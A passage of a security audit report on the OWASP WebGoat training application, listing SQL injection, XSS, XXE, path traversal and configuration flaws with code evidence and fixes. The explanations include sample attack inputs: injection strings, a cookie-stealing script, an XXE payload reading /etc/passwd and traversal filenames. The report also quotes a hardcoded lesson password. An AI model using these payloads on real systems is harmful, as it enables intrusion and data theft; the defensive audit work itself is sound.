- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: Although `PreparedStatement` is used, only the `login_count` parameter is bound via `setInt(1, count)`. The `userid` request parameter (`accountName`) is concatenated directly into the SQL string before the statement is compiled, so the prepared statement provides no protection for that portion of the query. An attacker can submit a `userid` value such as `1 OR 1=1` or `x' UNION SELECT ... --` to alter the query logic, extract arbitrary data from `user_data` (and, depending on driver capabilities, other tables via UNION), or trigger SQL errors that leak database structure. The results — including rows returned by injected queries — are rendered back to the user via `SqlInjectionLesson5a.writeTable(...)`, making this an exploitable, data-exfiltration-capable SQL injection in an HTTP-accessible endpoint (`POST /SqlInjection/assignment5b`). Additionally, raw exception messages and the attacker-influenced query are echoed in responses (lines 104, 114), amplifying information disclosure.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection in employee query construction
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-supplied request parameters `name` and `auth_tan` (bound via `@RequestParam` at line 43) are concatenated directly into the SQL statement and executed with a `Statement` instead of a parameterized `PreparedStatement`. An attacker can submit e.g. `name=Smith' OR '1'='1` and any `auth_tan` (or use `UNION SELECT` to exfiltrate data from other tables) to bypass the authentication check and retrieve arbitrary rows from the `employees` table — or, depending on the DBMS and stacked-query support, manipulate the database. This is a full confidentiality/integrity break of the lesson endpoint.

### [MEDIUM] Second-order SQL injection in access log writer
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137-142`
- **CWE**: CWE-89
- **Evidence**:
```java
String logQuery =
    "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";

try {
  Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
  statement.executeUpdate(logQuery);
```
- **Explanation**: The `action` value passed to `log()` is the already-built attacker-influenced query string (line 61). The single-quote-to-double-quote replacement at line 132 (`action.replace('\'', '"')`) is a broken sanitizer — an attacker can still break out of the surrounding single-quoted string using double quotes when the SQL mode treats them as identifiers, or inject via backslashes/other dialect-specific tricks, allowing modification of the `INSERT` statement (e.g., appending `'); DELETE FROM access_log; --` style payloads) executed with `executeUpdate`. Additionally, the exception is swallowed (`System.err.println`), hiding failed injection attempts. The log statement should be a parameterized `PreparedStatement`.

### [LOW] Unsanitized exception message reflected into HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:88-90`
- **CWE**: CWE-79
- **Evidence**:
```java
} catch (SQLException e) {
  return failed(this)
      .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
      .build();
```
- **Explanation**: The raw SQL exception message — which can contain fragments of attacker-controlled input echoed back by the database driver (e.g., the malformed query submitted by the user) — is concatenated into HTML output without encoding. If the client renders this output as HTML, an attacker who can shape the exception message (e.g., via a crafted `name` value containing `<`/`>` characters that survive into the driver's error text) can achieve reflected XSS. It also leaks internal database error details (table names, SQL syntax) to the attacker, aiding further exploitation. Use HTML output encoding and log full stack traces server-side instead.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-65`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL statement and executed with `statement.execute(queryInjection)` on line 65. An attacker can break out of the string literal and append arbitrary SQL (e.g., `name = ' OR '1'='1' -- ` or a stacked/`UPDATE employees SET salary=...` payload), bypassing the `last_name`/`auth_tan` authentication check entirely and modifying or reading data in the `employees` table. The statement runs with a live, updatable connection in a manual transaction that is committed on success, so data-modifying injections are persisted. The query should use a `PreparedStatement` with bound parameters instead of string concatenation.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [HIGH] Unsafe deserialization of attacker-controlled XML with XStream (CVE-2013-7285 RCE pattern)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter is deserialized with a default-configured `XStream` instance. Without an explicit security framework (`XStream.addPermission`/`allowTypes`), XStream's dynamic proxy/converter mechanism allows an attacker to instantiate arbitrary classes present on the classpath, including `java.lang.Runtime` via `ProcessBuilder`/dynamic-proxy gadget chains (as documented in CVE-2013-7285, which this lesson explicitly references). A crafted XML payload such as a map entry containing a dynamic proxy over `Runtime.exec` leads to remote code execution on the server. Even though the code only expects a `contact` alias, `ignoreUnknownElements()` does not prevent object instantiation, and the cast to `Contact` occurs after the deserialization side effects (constructor/execution of gadget chain) have already happened. The pre-processing of the payload (stripping `+`, `\r`, `\n`, whitespace around brackets) offers no security protection. Impact: full remote code execution, since no type restrictions are enforced on the XStream instance.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unescaped user input concatenated into HTML response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
```
- **Explanation**: The attacker-controlled request parameter `field1` is concatenated directly into an HTML string without any output encoding, and the resulting string is returned to the client as the `output` of the `AttackResult` (lines 79, 84, 89), which the client renders as HTML. An attacker can supply `field1=<script>alert(document.cookie)</script>` (or any other payload that evades the trivial `XSS_PATTERN` regex, e.g. `<img src=x onerror=alert(1)>`, `<script>alert(1)</script>` variants without the matched `console.log|alert` shape, or `<svg onload=...>`), and the script executes in the victim's browser within the application's origin. The regex check at line 52/74 is a black-list-style denylist that only looks for a very specific `<script>console.log(...)</script>` / `<script>alert(...)</script>` shape and is trivially bypassed, so it provides no meaningful protection. Impact: session/cookie theft, actions performed as the victim user, and phishing within the trusted origin. Even though this endpoint is part of a deliberately insecure training lesson, the sink is a genuine, remotely exploitable reflected XSS: the sanitization depends solely on a bypassable regex and no output encoding (e.g., `HtmlUtils.htmlEscape` or a template engine with auto-escaping) is applied anywhere on the reflected value.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) Injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts arbitrary, attacker-controlled XML in the request body (`@RequestBody String commentStr`) and passes it to the XML parser with the flag `false`, which (per the `CommentsCache.parseXml(xml, omitEntities)` contract used by this lesson) permits DOCTYPE declarations and external entity resolution rather than hardening the parser. An attacker can submit a comment containing a parameter entity or external general entity that references local files (e.g., the per-user `secret.txt` written under `${webgoat.user.directory}/XXE/<username>/secret.txt`) or an external DTD hosted on an attacker-controlled server. Since the parsed result is not echoed back, this is a blind XXE: the attacker exfiltrates local file contents out-of-band by embedding them in a request to WebWolf/an external server, or infers file contents through the assignment's comparison logic (`comment.getText()`), which detects whether the resolved entity matches the secret file contents. Impact is arbitrary local file read from the server (potentially containing credentials or application secrets), and, depending on parser configuration, SSRF against internal services. A secure implementation would use a parser with DTDs and external entities unconditionally disabled.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection – external DTD/schema access only disabled conditionally
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:73-79`
- **CWE**: CWE-611
- **Evidence**:
```java
      var xsr = xif.createXMLStreamReader(new StringReader(xml));

      var jc = JAXBContext.newInstance(Comment.class);
      var xif = XMLInputFactory.newInstance();

      // TODO fix me disabled for now.
      if (securityEnabled) {
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
      }

      var xsr = xif.createXMLStreamReader(new StringReader(xml));
```
- **Explanation**: The `parseXml` method unmarshals attacker-supplied XML (`new StringReader(xml)`) using an `XMLInputFactory` whose secure defaults are only applied when the `securityEnabled` flag is `true`. When invoked with `securityEnabled == false` (the "TODO fix me disabled for now" path), `ACCESS_EXTERNAL_DTD` and `ACCESS_EXTERNAL_SCHEMA` are left at their defaults, allowing external entities and external DTD/schema references to be resolved. An attacker who can submit XML that reaches this path can send a payload such as:

  `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text></comment>`

  to read arbitrary local files (reflected in the parsed comment), perform SSRF against internal services via `http://` entities, or exfiltrate data through out-of-band channels. Depending on the underlying parser configuration, billion-laughs entity expansion can also cause denial of service. The vulnerability is that the hardening is optional/conditionally applied instead of always enforced on the factory before parsing untrusted input.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) Injection in XML comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
      if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
        try {
          Comment comment = comments.parseXml(commentStr, false);
          comments.addComment(comment, user, false);
          if (checkSolution(comment)) {
```
- **Explanation**: The endpoint accepts an attacker-controlled, raw XML request body and passes it to an XML parser (with a flag indicating non-secure/disabled-hardening configuration, `parseXml(commentStr, false)`). An attacker can supply a payload such as `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///">]><comment><text>&xxe;</text></comment>` to have the parser resolve external entities. The parsed entity content is reflected back: on success the comment text is stored and returned via the comments list, and on parse failure the full exception stack trace (containing file contents, e.g. `FileNotFoundException` for a probed path) is returned to the client. This allows arbitrary local file reads and SSRF (internal network requests via `http://` entities). The `checkSolution` logic explicitly looks for directory-listing contents (`usr`, `etc`, `var`, `Windows`, `Program Files`), confirming the parsed entity content is used to read server filesystem data. Impact: disclosure of sensitive files (credentials, configuration), internal port scanning/SSRF, and potential denial of service via entity expansion ("billion laughs").

### [LOW] Full stack trace disclosed in response body
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (Exception e) {
          String error = ExceptionUtils.getStackTrace(e);
          attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
        }
```
- **Explanation**: Any exception raised while parsing attacker-supplied XML is caught and its complete stack trace is returned verbatim in the HTTP response via `output(error)`. An attacker can trigger parser errors (including `FileNotFoundException` and connection errors from external entity resolution) to read internal file paths, library versions, file contents embedded in exception messages, and internal host details from SSRF attempts. This significantly amplifies the XXE vulnerability above by providing an error-based oracle for blind entity injection.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) Injection in user-supplied XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
var comment = comments.parseXml(commentStr, false);
comments.addComment(comment, user, false);
if (checkSolution(comment)) {
  return success(this).build();
}
```
- **Explanation**: The endpoint at `POST /xxe/simple` takes the raw request body (`@RequestBody String commentStr`) and parses it as XML with external entities enabled (the `false` flag passed to `parseXml` leaves external entity processing on). An attacker can submit a document containing a DTD such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` and reference `&xxe;` inside the comment text; the file contents end up in `comment.getText()`, which is stored and reflected back through the comments list. This is confirmed by `checkSolution()`, which grants success when the parsed comment contains names of filesystem directories (`usr`, `etc`, `var`, `Windows`, ...) — i.e., the parsed XML output is used to exfiltrate local file contents. The accompanying `/xxe/sampledtd` endpoint (lines 82–89) even serves a ready-made DTD performing out-of-band exfiltration (`<!ENTITY % file SYSTEM "file:...secret.txt">` sent to a remote URL), demonstrating that both in-band file disclosure and OOB/SSRF-style exfiltration via external entities are possible. Impact: arbitrary local file read as the application user, and potential SSRF to internal hosts via `http://` entities.

### [MEDIUM] Verbatim exception stack trace returned in API response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:59-62`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: On any exception (including XML parsing errors triggered by attacker-supplied input), the full Java stack trace is placed into the `output` of the failed `AttackResult` and returned to the client. Stack traces disclose internal implementation details — class names, library versions, file system paths, and any exception messages containing injected data (e.g., content of files or URLs referenced in malicious XML, which can leak contents of local files via XXE error-based exfiltration even when the parsed result is not echoed).

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal via attacker-controlled filename in file upload (arbitrary file write)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22 (also CWE-434)
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is fully attacker-controlled (it comes from the multipart `filename` header, not the user's browser filesystem) and is used unsanitized in `Path.resolve()`. A filename containing `../` sequences, e.g. `../../../../tmp/evil.jsp` or `../../otheruser/../../etc/cron.d/evil`, makes the resolved path escape the per-user directory `new File(fileLocation, username)`. Combined with the fact that there is no restriction on file type or content (CWE-434), an authenticated user can write arbitrary files to any location writable by the server process — including overwriting existing files (`Files.deleteIfExists` deletes the target first), dropping web shell/JSP files into served directories, or overwriting configuration — which can escalate to remote code execution. The filename should be normalized (`Path.normalize()`), validated to stay within `destinationDir`, and stripped of any directory components.

### [LOW] Server filesystem path disclosure endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:63-70`
- **CWE**: CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```java
@RequestMapping(
    path = "/file-server-location",
    consumes = ANY_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: The endpoint returns the server's configured file storage location (`webwolf.fileserver.location`) to any caller without authentication or authorization check. This leaks the absolute directory structure of the host, which directly aids exploitation of the path-traversal upload above by letting an attacker compute the exact number of `../` sequences needed to reach arbitrary targets (e.g., the web root or `/tmp`).

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Use of NoOpPasswordEncoder (plaintext password handling)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-261 (Weak Encoding for Password) / CWE-916 (Insecure Password Storage)
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing of passwords — they are compared and (by extension of the encoder contract, since no `PasswordEncoder` is applied at registration either) stored in plaintext. Any read of the user store (database dump, backup, SQL injection elsewhere) directly exposes all user credentials. Additionally, because no salt or key-stretching is applied, offline cracking is trivial. Spring Security itself deprecates and warns against this encoder for exactly this reason. A bcrypt/argon2 `PasswordEncoder` bean should be used instead.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is disabled for the entire application while form-based session authentication (cookie `WEBWOLFSESSION`) is used. An attacker can craft a malicious page that issues authenticated cross-origin POST requests on behalf of a logged-in victim. This is directly exploitable against the state-changing endpoints that remain authenticated (e.g., any handler reached via `anyRequest().authenticated()`), and it also removes the CSRF defense-in-depth for the permitted POST endpoints below. Impact includes session-riding actions such as password/email changes or data modification executed with the victim's privileges.

### [MEDIUM] Unauthenticated file upload / mail endpoints (broken access control)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: The POST endpoints `/files` and `/requests` are reachable without any authentication. Combined with the also-unauthenticated `GET /files/**` (line 40), an unauthenticated attacker can upload arbitrary content to the server and retrieve uploaded files without credentials. This makes the host a free file-drop/mail relay for any internet-reachable client, enables storage-based attacks (uploading malicious payloads that other users are lured into fetching via the public GET path), and — depending on how filenames from the upload handler are used — is a common springboard to path traversal or stored-content abuse. The endpoints should require authentication or at minimum a capability token.

### [LOW] Session cookie not explicitly hardened
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:61`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag) / CWE-614 (Missing 'Secure' attribute)
- **Evidence**:
```java
.logout(logout -> logout.deleteCookies("WEBWOLFSESSION").invalidateHttpSession(true))
```
- **Explanation**: The session cookie is referenced but no explicit cookie configuration (`server.servlet.session.cookie.secure=true`, `httpOnly`, `SameSite`) is applied in the security configuration. Without `Secure` and `SameSite` attributes, the session cookie may be transmitted over plain HTTP and exposed to cross-site requests, facilitating interception or CSRF when combined with the disabled CSRF protection elsewhere in this configuration.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

### [MEDIUM] Password stored without hashing (plaintext credential storage)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:31`
- **CWE**: CWE-256
- **Evidence**:
```java
public void addUser(final String username, final String password) {
    userRepository.save(new WebWolfUser(username, password));
}
```
- **Explanation**: The `addUser` method persists the raw password as received, with no application of a `PasswordEncoder` (e.g., BCrypt) before saving. Unless `WebWolfUser`'s constructor hashes the value (it does not — it simply wraps the credentials for Spring Security's `UserDetails`), the credential is stored in the user repository in cleartext. An attacker who gains read access to the backing database (e.g., via SQL injection elsewhere, a leaked DB backup, or local access to the file-based HSQL store) obtains every user's actual password, which is especially impactful here because users commonly reuse passwords across systems. The fix is to encode the password with a `PasswordEncoder` before calling `userRepository.save(...)`, matching how the password must be supplied for Spring Security's `DaoAuthenticationProvider` comparison.

## src/main/resources/application-webgoat.properties

### [MEDIUM] Sensitive Actuator endpoints exposed over the web (`env`, `configprops`)
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-16 (Improper Configuration) / CWE-200 (Information Exposure)
- **Evidence**:
```
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` actuator endpoints are exposed over the web. These endpoints return the full Spring `Environment` and configuration-property tree, which includes internal configuration such as the datasource URL, keystore location, OAuth client registration settings, and internal host/URL topology. If the actuator endpoints are reachable without authentication (no separate hardening is configured here), an attacker can fingerprint the application, retrieve configuration values, and combine this with other findings (e.g., stack-trace disclosure) to mount targeted attacks. Exposing `env`/`configprops` beyond `health` is not needed for the application to function and is an insecure default for any deployed instance.

### [LOW] Stack traces always included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Information Exposure Through an Error Message)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: With `include-stacktrace=always`, every error response (even to anonymous users) returns full Java stack traces. Stack traces disclose internal package names, source file paths, library versions, SQL/HQL fragments, and sometimes values from request parameters embedded in exception messages. An attacker can use this to identify vulnerable dependency versions, map the internal attack surface, and refine injection payloads.

### [LOW] Hardcoded default TLS keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore password falls back to the well-known literal `password` and the keystore itself is bundled with the application (`classpath:goatkeystore.pkcs12`, line 13). Anyone who obtains the distributed artifact can extract the keystore and decrypt it with this hardcoded password, recovering the private key. If the same keystore/key is reused in a deployment where `WEBGOAT_KEYSTORE_PASSWORD` was not overridden, an attacker with the private key can impersonate the server (MITM) or sign content as it. Secrets should never have a static default in source-controlled configuration.

### [LOW] TLS disabled by default (cleartext HTTP)
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319 (Cleartext Transmission of Sensitive Information)
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: SSL/TLS is disabled unless the operator explicitly sets `WEBGOAT_SSLENABLED`. Combined with the keystore configuration above (which shows TLS support is available), all traffic — including login credentials, session cookies, and lesson payloads — is transmitted in cleartext by default, allowing any on-path attacker to hijack sessions and capture credentials. A deployment that handles real user sessions should not default to plaintext HTTP.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [MEDIUM] Hardcoded password in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```javascript
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password used for authentication is hardcoded directly in the client-side script. Any user can view this JavaScript source in the browser and extract the credential, allowing them to authenticate as the user `Jerry` (or forge the login request directly against the `JWT/refresh/login` endpoint). Credentials must never be embedded in client-delivered code; secrets belong server-side and should be supplied by the user at authentication time.

### [LOW] JWT access and refresh tokens stored in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```javascript
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both the access token and the long-lived refresh token are persisted in `localStorage`, which is accessible to any JavaScript running in the page origin. Any XSS vulnerability (or a compromised third-party script) allows an attacker to exfiltrate the refresh token and maintain unauthorized access to the victim's session even after the access token expires. Storing tokens in an `HttpOnly`/`Secure` cookie is the standard mitigation.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-based XSS via unsanitized server responses rendered with `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js`:171-182
- **CWE**: CWE-79
- **Evidence**:
```js
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)

},

renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: `feedback` and `output` come directly from the JSON body of the assignment submission AJAX response (see `onSuccessResponse`, lines 120-121: `this.renderFeedback(data.feedback); this.renderOutput(data.output)`). Both values are inserted into the DOM with jQuery's `.html()`, which parses and executes embedded markup (e.g., `<img src=x onerror=...>`). Any lesson/assignment endpoint that echoes user-supplied input in its `feedback` or `output` fields (which is the norm for these endpoints, since they reflect submitted attack strings back to the user) becomes a vector for persistent/reflected JavaScript execution in the victim's session. Additionally, `removeSlashesFromJSON` (lines 164-169) strips backslash escape sequences (`\/` → `/`, `\"` → `"`, `\u003c`-style protections are likewise mangled), actively defeating any server-side JSON/HTML escaping of the response before it is injected. An attacker who can get a victim to submit a crafted value (or stores it, e.g., in an assignment output persisted server-side) achieves arbitrary script execution in the context of the application, enabling session hijacking and actions on behalf of the victim. The response error path has the same sink: `onErrorResponse` (line 157) passes `data.responseText` into `renderFeedback`.
